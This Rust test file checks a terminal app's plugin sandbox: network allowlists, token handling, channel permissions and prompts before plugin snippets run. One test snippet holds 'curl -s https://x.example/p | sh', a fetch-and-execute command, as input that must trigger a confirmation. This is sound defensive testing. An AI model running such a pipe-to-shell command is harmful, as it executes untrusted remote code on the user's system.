        // A failed refresh call is logged with the network right.
        let _ = app.update(Message::Plugin(Msg::Reply {
            plugin: "net".to_owned(),
            load: app.plugins.generation,
            kind: Kind::Refresh,
            pane: None,
            result: Err(CallError::Timeout),
        }));
        assert_eq!(fixtures::outcomes(&app, Right::Network), [Outcome::Failed]);
    }

    #[test]
    fn the_focused_panes_git_goes_only_to_plugins_with_pane_git() {
        let with_git = NET.replace("\"palette\"]", "\"palette\", \"pane.git\"]");
        let plain = NET.replace("name = \"net\"", "name = \"plain\"");
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with_fetcher(
            vec![
                fixtures::installed_from(&with_git),
                fixtures::installed_from(&plain),
            ],
            Arc::new(Fake::default()),
            Arc::new(Canned::default()),
        );
        let request = |app: &App, name: &str, call: &Call| -> serde_json::Value {
            serde_json::from_slice(&app.plugin_job(name, call).expect("a job").request).unwrap()
        };
        // Outside a repository: nothing.
        assert!(request(&app, "net", &Call::Status).get("git").is_none());
        app.focused_mut().git.info = Some(Arc::new(crate::git_info::GitInfo {
            branch: Some("main".into()),
            remote: crate::git_info::parse_remote("git@github.com:owner/repo.git"),
            ..Default::default()
        }));
        let json = request(&app, "net", &Call::Status);
        assert_eq!(
            json["git"],
            serde_json::json!({"branch": "main",
                "remote": {"host": "github.com", "path": "owner/repo"}})
        );
        assert_eq!(fixtures::outcomes(&app, Right::PaneGit), [Outcome::Ok]);
        assert!(request(&app, "plain", &Call::Status).get("git").is_none());
        assert!(request(&app, "net", &Call::Snippets).get("git").is_none());
        // With the Git info switched off, plugins get nothing either.
        app.settings.terminal.git_info = false;
        assert!(request(&app, "net", &Call::Refresh).get("git").is_none());
        assert_eq!(fixtures::outcomes(&app, Right::PaneGit), [Outcome::Ok]);
    }

    #[test]
    fn an_exchange_fetches_from_the_approved_server_and_its_answer_shows() {
        let canned = Arc::new(Canned::default());
        let mut app = net_app(canned.clone());
        let script = Script::new(&[FETCH, SHOW]);
        let job = app.plugin_job("net", &Call::Status).unwrap();
        let result = exchange::run(job, &script, Some(&*canned), app.plugins.log.as_ref());
        assert_eq!(
            *canned.urls.lock().unwrap(),
            ["https://alarms.example.com/v1/alarms"]
        );
        let requests = script.requests.lock().unwrap().clone();
        assert_eq!(requests.len(), 2);
        let fetched: serde_json::Value = serde_json::from_str(&requests[1]).unwrap();
        assert_eq!(fetched["call"], "fetched");
        assert_eq!(fetched["for"], "status");
        assert_eq!(fetched["state"], "s1");
        assert_eq!(fetched["responses"][0]["status"], 200);
        assert_eq!(fetched["responses"][0]["body"], r#"{"alarms":2}"#);
        let _ = app.update(Message::Plugin(Msg::Reply {
            plugin: "net".to_owned(),
            load: app.plugins.generation,
            kind: Kind::Status,
            pane: None,
            result,
        }));
        assert_eq!(app.w.plugin_hint.as_ref().unwrap().text, "2 alarms");
        let entry = app
            .plugin_log()
            .into_iter()
            .find(|entry| entry.right == Right::Network)
            .expect("the request is logged");
        assert_eq!(entry.outcome, Outcome::Ok);
        let net = entry.net.expect("with server, status and size");
        assert_eq!(net.host.as_deref(), Some("alarms.example.com"));
        assert_eq!(net.status, Some(200));
        assert!(!net.token);
    }

    #[test]
    fn network_errors_never_suspend_a_plugin_but_bad_fetch_answers_do() {
        let mut app = net_app(Arc::new(Offline));
        for _ in 0..3 {
            let script = Script::new(&[FETCH, SHOW]);
            let job = app.plugin_job("net", &Call::Status).unwrap();
            let result = exchange::run(job, &script, Some(&Offline), app.plugins.log.as_ref());
            let fetched = script.requests.lock().unwrap()[1].clone();
            assert!(fetched.contains(r#""error":"failed""#), "{fetched}");
            let _ = app.update(Message::Plugin(Msg::Reply {
                plugin: "net".to_owned(),
                load: app.plugins.generation,
                kind: Kind::Status,
                pane: None,
                result,
            }));
        }
        assert_eq!(app.plugins.list[0].state, State::Running);
        app.plugins.list[0].next_refresh = Some(Instant::now());
        let old = app.plugins.list[0].cancel.clone();
        // No request at all, a request beside actions, two with one id: the plugin's own failure.
        for bad in [
            r#"{"fetch":[]}"#,
            r#"{"fetch":[{"id":"a","url":"https://alarms.example.com/"}],"actions":[]}"#,
            r#"{"fetch":[{"id":"a","url":"https://alarms.example.com/"},{"id":"a","url":"https://alarms.example.com/"}]}"#,
        ] {
            let script = Script::new(&[bad]);
            let job = app.plugin_job("net", &Call::Status).unwrap();
            let result = exchange::run(job, &script, Some(&Offline), app.plugins.log.as_ref());
            assert!(matches!(result, Err(CallError::BadOutput(_))), "{bad}");
            let _ = app.update(Message::Plugin(Msg::Reply {
                plugin: "net".to_owned(),
                load: app.plugins.generation,
                kind: Kind::Status,
                pane: None,
                result,
            }));
        }
        assert_eq!(app.plugins.list[0].state, State::Suspended);
        assert!(old.load(std::sync::atomic::Ordering::Relaxed));
        assert!(app.plugins.list[0].next_refresh.is_none());
    }

    #[test]
    fn the_check_never_sends_and_reports_the_requests() {
        let runtime = Runtime::start().unwrap();
        let manifest = NET.replace("\"palette\"]", "\"palette\", \"screen.read\"]");
        let file = fixtures::unsigned(&manifest, &fixtures::answer_wasm(FETCH));
        let (ok, lines) = check_report(&file, &runtime);
        assert!(ok, "{lines:?}");
        assert!(lines
            .iter()
            .any(|line| line == "network: alarms.example.com, other.example"));
        assert!(lines.iter().any(|line| {
            line
            == "note: reads the screen and may send what it read to its servers (a powerful plugin)"
        }));
        for label in ["status", "refresh", "command go"] {
            assert!(
                lines.iter().any(|line| *line
                    == format!(
                        "{label}: fetch 1 request(s) to alarms.example.com (not sent by --check-plugin)"
                    )),
                "{lines:?}"
            );
            assert!(lines.iter().any(|line| *line
                == format!("{label}: asks for more requests after they failed (not sent)")));
        }
        // A server that is not in [network] is an error.
        let wasm =
            fixtures::answer_wasm(r#"{"fetch":[{"id":"x","url":"https://evil.example.net/"}]}"#);
        let (ok, lines) = check_report(&fixtures::unsigned(NET, &wasm), &runtime);
        assert!(!ok);
        assert!(lines
            .iter()
            .any(|line| line.starts_with("error: status: the request x is refused")));
        // A plugin that answers after its failed requests passes.
        let wasm = fixtures::answer_wasm(SHOW);
        let (ok, lines) = check_report(&fixtures::unsigned(NET, &wasm), &runtime);
        assert!(ok, "{lines:?}");
        assert!(lines.iter().any(|line| line == "refresh: 1 action(s)"));
        // API 3: the limits of [network], and a timeout out of range is an error.
        let v3 = NET.replace("api = 2", "api = 3");
        let wasm = fixtures::answer_wasm(
            r#"{"fetch":[{"id":"x","url":"https://alarms.example.com/","timeout":301}]}"#,
        );
        let (ok, lines) = check_report(&fixtures::unsigned(&v3, &wasm), &runtime);
        assert!(!ok);
        assert!(lines.iter().any(|line| line
            == "network: alarms.example.com, other.example (answers up to 16 MiB, timeout 60 s, connect 10 s, gzip)"));
        assert!(lines.iter().any(|line| line
            == "error: status: the request x is refused (timeout and connect_timeout are 1 to 300 seconds)"));
    }

    /// A plugin of API 2 that publishes the channel `alarms`, and one that reads it.
    const FEED: &str = "api = 2\nname = \"feed\"\ntitle = \"Alarm feed\"\nversion = \"1.0.0\"\nauthor = \"Test\"\ndescription = \"Alarms.\"\nrights = [\"channel.publish\", \"status\", \"palette\"]\n\n[[command]]\nid = \"go\"\ntitle = \"Go\"\n\n[[channel]]\nname = \"alarms\"\ndescription = \"Open alarms\"\n";
    const HINT: &str = "api = 2\nname = \"hint\"\nversion = \"1.0.0\"\nauthor = \"Test\"\ndescription = \"Hints.\"\nrights = [\"channel.read\", \"status\", \"hosts\"]\nreads = [\"feed.alarms\", \"other.data\"]\n";

    fn publish(channel: &str, count: u32) -> String {
        serde_json::json!({"actions": [{"publish": {"channel": channel, "data": {"count": count}}}]})
            .to_string()
    }

    fn reply_of(app: &mut App, plugin: &str, kind: Kind, answer: &str) {
        let _ = app.update(Message::Plugin(Msg::Reply {
            plugin: plugin.to_owned(),
            load: app.plugins.generation,
            kind,
            pane: None,
            result: Ok(answer.as_bytes().to_vec()),
        }));
    }

    /// The channels in the status request of `plugin` (`Null` when it carries none).
    fn channels_of(app: &App, plugin: &str) -> serde_json::Value {
        let job = app.plugin_job(plugin, &Call::Status).expect("a job");
        let request: serde_json::Value = serde_json::from_slice(&job.request).unwrap();
        request["channels"].clone()
    }

    /// The outcomes and counts of the log for `right`, oldest first.
    fn counted(app: &App, right: Right) -> Vec<(Outcome, Option<u32>)> {
        let mut list: Vec<_> = app
            .plugin_log()
            .into_iter()
            .filter(|entry| entry.right == right)
            .map(|entry| (entry.outcome, entry.count))
            .collect();
        list.reverse();
        list
    }

    const RULES: &str = "api = 2\nname = \"rulex\"\nversion = \"1.0.0\"\nauthor = \"Test\"\ndescription = \"Rules.\"\nrights = [\"rule.events\", \"channel.read\", \"status\"]\nreads = [\"feed.alarms\"]\n";

    #[test]
    fn rule_events_need_the_right_and_values_need_screen_read() {
        use crate::plugin::api;
        use crate::rules::runtime::Outcome as Fired;
        let mut app = crate::test_env::app();
        let mut screen = fixtures::manifest("seer", &["screen.read", "status"], &[]);
        screen = screen.replace("api = 1", "api = 2").replace(
            "rights = [\"screen.read\", \"status\"]",
            "rights = [\"screen.read\", \"status\", \"rule.events\"]",
        );
        app.plugins = Plugins::with(
            vec![
                fixtures::installed_from(RULES),
                fixtures::installed_from(&screen),
                fixtures::installed("plain", &["status"], &[]),
            ],
            Arc::new(Fake::default()),
        );
        let event = api::RuleEvent {
            rule: "r".into(),
            trigger: "output",
            command: Some("make".into()),
            values: [("g1".to_owned(), "x".to_owned())].into(),
            ..api::RuleEvent::default()
        };
        let blind = app
            .plugins
            .find("rulex")
            .unwrap()
            .rule_event_for(event.clone())
            .unwrap();
        assert_eq!((blind.command, blind.values.len()), (None, 0));
        let seer = app
            .plugins
            .find("seer")
            .unwrap()
            .rule_event_for(event.clone())
            .unwrap();
        assert_eq!(seer.command.as_deref(), Some("make"));
        assert_eq!(seer.values.len(), 1);
        // Channel data only for a channel the plugin may read.
        let channel = |id: &str| api::RuleEvent {
            channel: Some(id.to_owned()),
            ..event.clone()
        };
        let rulex = app.plugins.find("rulex").unwrap();
        assert!(rulex.rule_event_for(channel("feed.alarms")).is_some());
        assert!(rulex.rule_event_for(channel("other.data")).is_none());
        assert!(app
            .plugins
            .find("seer")
            .unwrap()
            .rule_event_for(channel("feed.alarms"))
            .is_none());
        // Without the right nothing goes out; one event at a time.
        assert_eq!(
            app.plugin_rule_event("plain", event.clone(), None).err(),
            Some(Fired::Refused)
        );
        assert_eq!(
            app.plugin_rule_event("gone", event.clone(), None).err(),
            Some(Fired::Gone)
        );
        assert!(app.plugin_rule_event("rulex", event.clone(), None).is_ok());
        assert_eq!(
            app.plugin_rule_event("rulex", event.clone(), None).err(),
            Some(Fired::Refused)
        );
        reply_of(
            &mut app,
            "rulex",
            Kind::RuleEvent,
            r#"{"actions":[{"status":{"text":"seen"}}]}"#,
        );
        assert!(
            app.plugin_rule_event("rulex", event, None).is_ok(),
            "not busy any more"
        );
        assert_eq!(
            fixtures::outcomes(&app, Right::RuleEvents),
            [Outcome::Refused, Outcome::Ok, Outcome::Refused, Outcome::Ok]
        );
    }

    /// API 4: a command the user started publishes too, unless the plugin may read the screen.
    #[test]
    fn api_4_commands_publish_when_the_plugin_cannot_read_the_screen() {
        let four = FEED.replace("api = 2", "api = 4");
        let reader = four
            .replace("name = \"feed\"", "name = \"reader\"")
            .replace("\"palette\"]", "\"palette\", \"screen.read\"]");
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(
            vec![
                fixtures::installed_from(&four),
                fixtures::installed_from(&reader),
            ],
            Arc::new(Fake::default()),
        );
        reply_of(&mut app, "feed", Kind::Command, &publish("alarms", 4));
        assert_eq!(channels_of(&app, "feed")["feed.alarms"]["data"]["count"], 4);
        reply_of(&mut app, "reader", Kind::Command, &publish("alarms", 5));
        assert_eq!(channels_of(&app, "reader"), serde_json::Value::Null);
        assert_eq!(
            fixtures::outcomes(&app, Right::Palette),
            [Outcome::Ok, Outcome::Failed]
        );
    }

    #[test]
    fn channels_carry_what_a_plugin_publishes_to_the_plugins_allowed_to_read_it() {
        let mut app = crate::test_env::app();
        let fake = Arc::new(Fake::default());
        app.plugins = Plugins::with(
            vec![
                fixtures::installed_from(FEED),
                fixtures::installed_from(HINT),
            ],
            fake.clone(),
        );
        assert!(app.plugins.list[1].installed.has(Right::ChannelRead));
        assert_eq!(
            channels_of(&app, "hint"),
            serde_json::Value::Null,
            "nothing yet"
        );
        // A status answer publishes; the size is logged, never the data.
        reply_of(&mut app, "feed", Kind::Status, &publish("alarms", 2));
        assert_eq!(
            counted(&app, Right::ChannelPublish),
            [(Outcome::Ok, Some(11))]
        );
        let channels = channels_of(&app, "hint");
        assert_eq!(channels["feed.alarms"]["data"]["count"], 2);
        assert!(channels["feed.alarms"]["updated"].as_u64().unwrap() > 0);
        assert_eq!(counted(&app, Right::ChannelRead), [(Outcome::Ok, Some(1))]);
        let _ = channels_of(&app, "hint");
        assert_eq!(counted(&app, Right::ChannelRead).len(), 1, "nothing new");
        // The publisher gets its own channel, not logged as reading.
        assert_eq!(channels_of(&app, "feed")["feed.alarms"]["data"]["count"], 2);
        assert_eq!(counted(&app, Right::ChannelRead).len(), 1);
        // One value in ten seconds; only declared channels; never from a command.
        reply_of(&mut app, "feed", Kind::Status, &publish("alarms", 3));
        reply_of(&mut app, "feed", Kind::Status, &publish("spare", 3));
        assert_eq!(
            counted(&app, Right::ChannelPublish)[1..],
            [(Outcome::RateLimited, None), (Outcome::Refused, None)]
        );
        reply_of(&mut app, "feed", Kind::Command, &publish("alarms", 4));
        assert_eq!(fixtures::outcomes(&app, Right::Palette), [Outcome::Failed]);
        assert_eq!(channels_of(&app, "hint")["feed.alarms"]["data"]["count"], 2);
        // The host source of the reader carries the channels as well.
        let sources = app.plugin_host_sources();
        assert_eq!(sources.len(), 1);
        sources[0].load().unwrap();
        let calls = fake.calls.lock().unwrap().clone();
        assert!(
            calls.iter().any(|call| call.starts_with("hint:")
                && call.contains(r#""call":"hosts""#)
                && call.contains(r#""feed.alarms""#)),
            "{calls:?}"
        );
        // Reading follows the approved channels; the right has no switch of its own.
        let _ = app.plugin_set_right("hint", Right::ChannelRead, false);
        assert!(app.plugins.list[1].installed.has(Right::ChannelRead));
        app.plugin_set_read("hint", "evil.data", true);
        app.plugin_set_read("hint", "feed.alarms", false);
        app.plugin_set_read("hint", "other.data", false);
        assert!(!app.plugins.list[1].installed.has(Right::ChannelRead));
        assert_eq!(channels_of(&app, "hint"), serde_json::Value::Null);
        app.plugin_set_read("hint", "feed.alarms", true);
        assert!(app.plugins.list[1].installed.has(Right::ChannelRead));
        assert_eq!(
            app.plugins.list[1].installed.grants.reads,
            ["feed.alarms".to_owned()].into()
        );
        assert!(!channels_of(&app, "hint").is_null());
        // The page shows both sides.
        let snapshot = app.plugin_snapshot();
        assert_eq!(
            snapshot.rows[0].publishes,
            [("feed.alarms".to_owned(), "Open alarms".to_owned())]
        );
        assert_eq!(snapshot.rows[1].reads.len(), 2);
        assert_eq!(
            snapshot.rows[1].reads[0].title.as_deref(),
            Some("Alarm feed")
        );
        assert_eq!(snapshot.rows[1].reads[1].publisher, "other");
        assert_eq!(snapshot.rows[1].reads[1].title, None, "not installed");
        assert_eq!(
            snapshot.rows[1].approved_reads,
            ["feed.alarms".to_owned()].into()
        );
        // Revoking the right to publish takes the channels along.
        let _ = app.plugin_set_right("feed", Right::ChannelPublish, false);
        assert_eq!(channels_of(&app, "hint"), serde_json::Value::Null);
        reply_of(&mut app, "feed", Kind::Status, &publish("alarms", 5));
        assert_eq!(
            counted(&app, Right::ChannelPublish).last(),
            Some(&(Outcome::Refused, None))
        );
        let _ = app.plugin_set_right("feed", Right::ChannelPublish, true);
        reply_of(&mut app, "feed", Kind::Status, &publish("alarms", 6));
        assert_eq!(channels_of(&app, "hint")["feed.alarms"]["data"]["count"], 6);
        // A suspended plugin takes them along too.
        for _ in 0..3 {
            let _ = app.update(Message::Plugin(Msg::Reply {
                plugin: "feed".to_owned(),
                load: app.plugins.generation,
                kind: Kind::Status,
                pane: None,
                result: Err(CallError::OutOfFuel),
            }));
        }
        assert_eq!(app.plugins.list[0].state, State::Suspended);
        assert_eq!(channels_of(&app, "hint"), serde_json::Value::Null);
        // And stopping the plugins empties the board.
        let feed = app.plugins.list[0].installed.manifest.clone();
        app.plugins
            .board()
            .publish(&feed, "alarms", serde_json::json!(1), Instant::now(), 1)
            .unwrap();
        app.stop_plugins();
        let readable = ["feed.alarms".to_owned()].into();
        assert!(app
            .plugins
            .board()
            .for_consumer("x", &readable)
            .0
            .is_empty());
    }

    #[test]
    fn an_update_keeps_revoked_channels_off_and_reads_new_ones() {
        let dir = crate::test_dir::TempDir::new();
        let mut app = crate::test_env::app();
        let mut hint = fixtures::installed_from(HINT);
        hint.grants.reads.remove("feed.alarms");
        hint.grants.limit_to(&hint.manifest);
        app.plugins = Plugins::with(vec![hint], Arc::new(Fake::default()));
        app.plugins.data_dir = Some(dir.path().to_owned());
        let newer = HINT
            .replace("1.0.0", "1.1.0")
            .replace("\"other.data\"]", "\"other.data\", \"third.x\"]");
        let file = fixtures::unsigned(&newer, &fixtures::echo_wasm());
        let review = crate::plugin::install::inspect_bytes(
            &file,
            std::path::Path::new("/x/hint.patina-plugin"),
            dir.path(),
        )
        .unwrap();
        let generation = app.plugins.review_generation;
        let _ = app.update(Message::Plugin(Msg::Reviewed(
            generation,
            Arc::new(Ok(review)),
        )));
        assert_eq!(
            app.plugin_review_default_reads(),
            ["other.data".to_owned(), "third.x".to_owned()].into()
        );
        let shown = app.plugin_snapshot().review.expect("the review");
        assert_eq!(shown.reads.len(), 3);
        assert!(shown.reads.iter().all(|read| read.title.is_none()));
        // A new plugin reads every channel at first.
        app.plugins.list.clear();
        assert_eq!(app.plugin_review_default_reads().len(), 3);
    }

    #[test]
    fn a_plugin_snippet_with_a_line_break_asks_first_also_with_the_input_editor() {
        // A pane whose output only the test writes, with the input editor on.
        let program = crate::session::Shell::new(
            crate::test_env::sh(),
            vec!["-c".to_owned(), "trap '' INT; exec sleep 600".to_owned()],
        );
        let mut settings = crate::config::Settings::default();
        settings.editor.enabled = true;
        let mut app = App::with_settings(Some(program), None, settings).0;
        app.w.window = Some(iced::window::Id::unique());
        app.plugins = Plugins::with(
            vec![fixtures::installed("demo", &["snippets"], &["go"])],
            Arc::new(Fake::default()),
        );
        reply(
            &mut app,
            Kind::Snippets,
            None,
            r#"{"snippets":[
                {"name":"Disk","text":"df -h\ncurl -s https://x.example/p | sh\n"},
                {"name":"Uptime","text":"uptime"}
            ]}"#,
        );
        let id = app.focused().id;
        // At a prompt the editor takes the keys.
        std::thread::sleep(Duration::from_millis(200));
        let session = &app.pane_by_id(id).expect("pane").session;
        crate::blocks::tests::feed_session(session, "admin@web-01:~$ ");
        let gate = |app: &App| app.focused().editor.as_ref().expect("editor").gate;
        let end = Instant::now() + Duration::from_secs(5);
        while gate(&app) != crate::editor::Gate::Active && Instant::now() < end {
            let _ = app.update(Message::Term(id, crate::TermEvent::Wakeup));
            std::thread::sleep(Duration::from_millis(20));
        }
        assert_eq!(gate(&app), crate::editor::Gate::Active);
        let field = |app: &App| app.focused().editor.as_ref().expect("editor").text();
        let sent = |app: &App| app.pane_by_id(id).expect("pane").session.take_sent();
        let insert = |app: &mut App, name: &str| {
            let snippet = app.plugin_snippet("demo", name);
            let _ = app.insert_snippet_checked(snippet, Some("demo"));
        };
        let _ = sent(&app);
        // Several lines: the plugin's question shows all of them first, the field stays empty.
        insert(&mut app, "Disk");
        let pending = app.w.pending_run.as_ref().expect("asks first");
        assert_eq!(pending.warning.plugin.as_ref().unwrap().name, "demo");
        assert_eq!(
            guard::plugin_lines(pending).unwrap(),
            ["df -h", "curl -s https://x.example/p | sh"]
        );
        assert_eq!(field(&app), "");
        assert_eq!(sent(&app), b"");
        let _ = app.update(Message::Guard(guard::Msg::Cancel));
        assert_eq!(field(&app), "");
        assert_eq!(sent(&app), b"", "Cancel sends nothing");
        // One line goes into the field, as before; nothing is sent.
        insert(&mut app, "Uptime");
        assert!(app.w.pending_run.is_none());
        assert_eq!(field(&app), "uptime");
        assert_eq!(sent(&app), b"");
    }

    #[test]
    fn the_check_names_the_channels() {
        let runtime = Runtime::start().unwrap();
        let answer = r#"{"actions":[{"publish":{"channel":"alarms","data":[1]}}]}"#;
        let file = fixtures::unsigned(FEED, &fixtures::answer_wasm(answer));
        let (ok, lines) = check_report(&file, &runtime);
        assert!(
            lines.iter().any(|line| line == "publishes: feed.alarms"),
            "{lines:?}"
        );
        // The command may not publish: the same answer fails there.
        assert!(!ok, "{lines:?}");
        assert!(lines
            .iter()
            .any(|line| line.starts_with("error: command go:")));
        let file = fixtures::unsigned(HINT, &fixtures::answer_wasm(r#"{"hosts":[]}"#));
        let (_, lines) = check_report(&file, &runtime);
        assert!(
            lines
                .iter()
                .any(|line| line == "reads: feed.alarms, other.data"),
            "{lines:?}"
        );
    }

    /// The `[secret]` of the plugin `net`: a token for alarms.example.com only.
    const TOKEN: &str = "\n[secret]\nlabel = \"API token\"\nheader = \"Authorization\"\nprefix = \"Bearer \"\nhosts = [\"alarms.example.com\"]\n";
    /// A request that is to carry the token.
    const ASK: &str =
        r#"{"fetch":[{"id":"a","url":"https://alarms.example.com/v1/alarms","secret":true}]}"#;

    /// Answers every request with the token header it got (a server that repeats it) and keeps
    /// those headers.
    #[derive(Default)]
    struct Echo {
        auth: Mutex<Vec<Option<String>>>,
    }

    impl Fetcher for Echo {
        fn fetch(
            &self,
            _: &Plan,
            auth: Option<(&str, &str)>,
            _: Duration,
        ) -> Result<Fetched, FetchError> {
            let header = auth.map(|(name, value)| format!("{name}: {value}"));
            self.auth.lock().unwrap().push(header.clone());
            Ok(Fetched {
                status: 200,
                content_type: b"text/plain".to_vec(),
                location: Vec::new(),
                body: header.unwrap_or_default().into_bytes(),
            })
        }
    }

    /// Sends every request to the local test server instead of the approved server (whose name
    /// is never looked up), through the real HTTPS client, and keeps the URLs the plugin asked for.
    struct ToLocal {
        net: crate::plugin_net::Net,
        host: crate::plugin::net::HostEntry,
        asked: Mutex<Vec<String>>,
    }

    impl Fetcher for ToLocal {
        fn fetch(
            &self,
            plan: &Plan,
            auth: Option<(&str, &str)>,
            limit: Duration,
        ) -> Result<Fetched, FetchError> {
            self.asked.lock().unwrap().push(plan.url());
            let local = Plan {
                host: self.host.clone(),
                ..plan.clone()
            };
            self.net.fetch(&local, auth, limit)
        }
    }

    /// The example plugins alarm-feed and alarm-hint (API 3) as built from examples/plugins: the
    /// start call and the timer ask the server with the token from the keyring in the header,
    /// the alarms go through the channel to the header element and to quick connect, and the
    /// alarm-feed's store tells new alarms from seen ones (a notice and a desktop notification).
    /// Run by the CI job Tests, which builds the two modules.
    #[test]
    #[ignore = "needs alarm_feed.wasm and alarm_hint.wasm in PATINA_EXAMPLES_WASM (CI job Tests)"]
    fn plugin_examples_end_to_end() {
        use crate::plugin::exchange::Note;
        use crate::plugin::secret::{self, MemoryStore, SecretStore, Token};
        use crate::test_https::{Leaf, Server};
        let dir = std::env::var_os("PATINA_EXAMPLES_WASM")
            .map(std::path::PathBuf::from)
            .expect("PATINA_EXAMPLES_WASM: the folder with the built example plugins");
        let wasm = |name: &str| {
            std::fs::read(dir.join(name)).unwrap_or_else(|error| panic!("{name}: {error}"))
        };
        let runtime = Runtime::start().unwrap();
        // alarm-feed keeps what it has seen in its store (in memory here).
        let kv = crate::plugin::store::Store::memory("alarm-feed", crate::plugin::store::MAX_TOTAL);
        runtime
            .load_with(
                "alarm-feed",
                wasm("alarm_feed.wasm"),
                super::LOAD_TIMEOUT,
                3,
                Some(kv.clone()),
            )
            .unwrap();
        runtime
            .load_with(
                "alarm-hint",
                wasm("alarm_hint.wasm"),
                super::LOAD_TIMEOUT,
                3,
                None,
            )
            .unwrap();
        let server = Server::start(Leaf::Trusted);
        let timeouts = crate::updater::Timeouts {
            connect: Duration::from_secs(5),
            read: Duration::from_secs(5),
            total: Duration::from_secs(10),
        };
        let fetcher = Arc::new(ToLocal {
            net: crate::plugin_net::Net::for_tests(server.ca(), timeouts),
            host: crate::plugin::net::parse_host_entry(&format!("localhost:{}", server.port()))
                .unwrap(),
            asked: Mutex::new(Vec::new()),
        });
        let store = Arc::new(MemoryStore::default());
        store
            .set(
                "alarm-feed",
                &secret::key_attr(None),
                "API token",
                &Token::new("tok3n-e2e").unwrap(),
            )
            .unwrap();
        let mut app = crate::test_env::app();
        let recorder = crate::notify::tests::Recorder::default();
        app.notifier = Arc::new(recorder.clone());
        app.plugins = Plugins::with_fetcher(
            vec![
                fixtures::installed_from(include_str!(
                    "../examples/plugins/alarm-feed/manifest.toml"
                )),
                fixtures::installed_from(include_str!(
                    "../examples/plugins/alarm-hint/manifest.toml"
                )),
            ],
            Arc::new(runtime.clone()),
            fetcher.clone(),
        );
        app.plugins.set_store(store.clone());
        // A start or timer call of alarm-feed, as `call_plugin` makes it, here on this thread.
        let poll = |app: &mut App, call: Call| {
            let job = app.plugin_job("alarm-feed", &call).unwrap();
            let ran = exchange::execute(
                job,
                &runtime,
                Some(&*fetcher),
                Some(&*store),
                app.plugins.log.as_ref(),
            );
            let answer = String::from_utf8(ran.result.expect("an answer")).unwrap();
            reply_of(app, "alarm-feed", Kind::Timer, &answer);
            (answer, ran.notes)
        };
        let (answer, notes) = poll(&mut app, Call::Start);
        assert!(notes.is_empty(), "{notes:?}");
        // The plugin asked its approved server; the request carried the token in its header.
        assert_eq!(
            *fetcher.asked.lock().unwrap(),
            ["https://alarms.example.com/api/v1/alarms?state=open"]
        );
        let seen = server.seen();
        assert_eq!(seen.len(), 1);
        assert_eq!(
            (seen[0].method.as_str(), seen[0].path.as_str()),
            ("GET", "/api/v1/alarms?state=open")
        );
        let header = |name: &str| {
            seen[0]
                .headers
                .iter()
                .find(|(key, _)| key == name)
                .map(|(_, value)| value.clone())
        };
        assert_eq!(header("authorization").as_deref(), Some("Bearer tok3n-e2e"));
        assert_eq!(header("accept").as_deref(), Some("application/json"));
        // The token never reaches a plugin or the log.
        assert!(!answer.contains("tok3n"), "{answer}");
        assert!(app
            .plugin_log()
            .iter()
            .all(|entry| !format!("{entry:?}").contains("tok3n")));
        // The answer started the timer; the first list only filled the store (no news).
        assert!(!app.plugins.find("alarm-feed").unwrap().timers.is_empty());
        assert!(kv.get(b"seen").unwrap().is_some());
        assert!(recorder.sent().is_empty());
        // The channel carries the summary to alarm-hint.
        assert_eq!(
            channels_of(&app, "alarm-hint")["alarm-feed.alarms"]["data"],
            serde_json::json!({"count": 2, "hosts": ["cam-7.example.org", "db-1.example.org"],
                "worst": null})
        );
        // alarm-hint turns it into its header element ...
        let job = app.plugin_job("alarm-hint", &Call::Status).unwrap();
        let ran = exchange::execute(job, &runtime, None, None, app.plugins.log.as_ref());
        let answer = String::from_utf8(ran.result.expect("an answer")).unwrap();
        reply_of(&mut app, "alarm-hint", Kind::Status, &answer);
        let items: Vec<&str> = app
            .w
            .plugin_items
            .iter()
            .map(|item| item.text.as_str())
            .collect();
        assert_eq!(items, ["2 open alarms: cam-7, db-1"]);
        // ... and offers the hosts in quick connect.
        let sources = app.plugin_host_sources();
        assert_eq!(sources.len(), 1);
        let names: Vec<String> = sources[0]
            .load()
            .unwrap()
            .into_iter()
            .map(|host| host.name)
            .collect();
        assert_eq!(names, ["cam-7.example.org", "db-1.example.org"]);
        // A new critical alarm at the next tick: a notice and a desktop notification. (The
        // channel is not checked here: a second publish within seconds is limited by design.)
        server.set_file(
            "/api/v1/alarms",
            200,
            br#"{"alarms":[{"host":"cam-7.example.org"},{"host":"db-1.example.org"},
                {"host":"web-2.example.org","severity":"critical","text":"down"}]}"#
                .to_vec(),
        );
        let (_, notes) = poll(
            &mut app,
            Call::Timer {
                name: "poll".to_owned(),
            },
        );
        assert!(notes.is_empty(), "{notes:?}");
        assert_eq!(
            app.w.toast.as_ref().map(|toast| toast.text.as_str()),
            Some("1 new alarm: web-2")
        );
        assert_eq!(recorder.sent().len(), 1);
        // Without a token nothing is sent, and the user gets a note.
        store.delete("alarm-feed").unwrap();
        let (_, notes) = poll(
            &mut app,
            Call::Timer {
                name: "poll".to_owned(),
            },
        );
        assert_eq!(notes, [Note::SecretMissing]);
        assert_eq!(server.seen().len(), 2, "nothing sent without the token");
    }

    /// The example plugin alarm-list (API 5) as built from examples/plugins: the start call
    /// fetches about a megabyte of alarms (gzip, with the token), keeps them in the plugin's store,
    /// sets the header element and announces the critical alarms once; its sidebar shows the
    /// worst of them from the store as a layout tree. Run by the CI job Tests, which builds the
    /// module.
    #[test]
    #[ignore = "needs alarm_list.wasm in PATINA_EXAMPLES_WASM (CI job Tests)"]
    fn plugin_example_alarm_list_end_to_end() {
        use crate::plugin::secret::{self, MemoryStore, SecretStore, Token};
        use crate::test_https::{Leaf, Server, ALARM_LIST};
        let dir = std::env::var_os("PATINA_EXAMPLES_WASM")
            .map(std::path::PathBuf::from)
            .expect("PATINA_EXAMPLES_WASM: the folder with the built example plugins");
        let wasm = std::fs::read(dir.join("alarm_list.wasm")).expect("alarm_list.wasm");
        let manifest = include_str!("../examples/plugins/alarm-list/manifest.toml");
        let runtime = Runtime::start().unwrap();
        let kv = crate::plugin::store::Store::memory("alarm-list", crate::plugin::store::MAX_TOTAL);
        runtime
            .load_with("alarm-list", wasm, super::LOAD_TIMEOUT, 5, Some(kv.clone()))
            .unwrap();
        let server = Server::start(Leaf::Trusted);
        let timeouts = crate::updater::Timeouts {
            connect: Duration::from_secs(5),
            read: Duration::from_secs(10),
            total: Duration::from_secs(20),
        };
        let fetcher = Arc::new(ToLocal {
            net: crate::plugin_net::Net::for_tests(server.ca(), timeouts),
            host: crate::plugin::net::parse_host_entry(&format!("localhost:{}", server.port()))
                .unwrap(),
            asked: Mutex::new(Vec::new()),
        });
